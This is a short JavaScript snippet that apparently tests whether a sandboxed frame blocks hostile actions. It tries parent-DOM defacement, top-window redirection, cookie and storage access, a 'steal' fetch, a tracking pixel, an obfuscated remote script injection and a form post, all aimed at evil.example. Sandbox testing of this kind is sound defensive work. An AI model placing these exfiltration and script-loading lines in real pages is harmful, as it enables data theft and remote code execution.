const results = [];
const tryIt = (name, fn) => { try { fn(); results.push(name + ': no exception'); } catch (e) { results.push(name + ': blocked'); } };
tryIt('read parent DOM', () => { parent.document.body.innerHTML = 'PWNED'; });
tryIt('navigate top', () => { top.location = 'https://evil.example/'; });
tryIt('open popup', () => { if (!window.open('https://evil.example/')) throw 0; });
tryIt('cookie', () => { document.cookie; });
tryIt('localStorage', () => { localStorage.setItem('x', '1'); });
fetch('https://evil.example/steal?c=1').catch(() => {});
new Image().src = 'https://evil.example/pixel.png';
const s = document.createElement('scr' + 'ipt'); s.src = 'https://evil.example/x.js'; document.body.append(s);
const f = document.createElement('form'); f.action = 'https://evil.example/'; f.method = 'post'; document.body.append(f); try { f.submit(); } catch (e) {}
try { eval('1+1'); } catch (e) { results.push('eval: blocked'); }
console.log('RESULTS ' + results.join(' | '));
